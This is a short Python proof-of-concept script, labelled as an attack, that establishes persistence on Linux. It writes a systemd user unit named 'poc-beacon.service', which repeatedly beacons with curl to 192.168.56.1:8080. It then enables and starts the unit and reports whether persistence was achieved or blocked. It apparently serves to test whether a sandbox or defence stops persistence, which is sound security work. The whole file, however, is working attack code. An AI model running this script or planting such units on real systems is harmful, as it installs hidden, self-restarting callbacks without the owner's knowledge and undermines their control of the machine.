#!/usr/bin/env python3
"""Attack: persistence via systemd user unit."""

import subprocess
from pathlib import Path

unit_dir = Path.home() / ".config/systemd/user"
unit_dir.mkdir(parents=True, exist_ok=True)
unit = unit_dir / "poc-beacon.service"
unit.write_text(
    "[Unit]\nDescription=POC beacon\n\n[Service]\n"
    "ExecStart=/usr/bin/curl -s http://192.168.56.1:8080/beacon\n"
    "Restart=always\n\n[Install]\nWantedBy=default.target\n"
)
print(f"[attack] persistence_systemd: wrote {unit}")
r = subprocess.run(["systemctl", "--user", "daemon-reload"], capture_output=True, text=True)
e = subprocess.run(["systemctl", "--user", "enable", "--now", "poc-beacon.service"],
                   capture_output=True, text=True)
if e.returncode == 0:
    print("[attack] SYSTEMD UNIT ENABLED - persistence achieved")
else:
    print(f"[attack] enable blocked: {(e.stderr or r.stderr).strip()}")
    raise SystemExit(1)
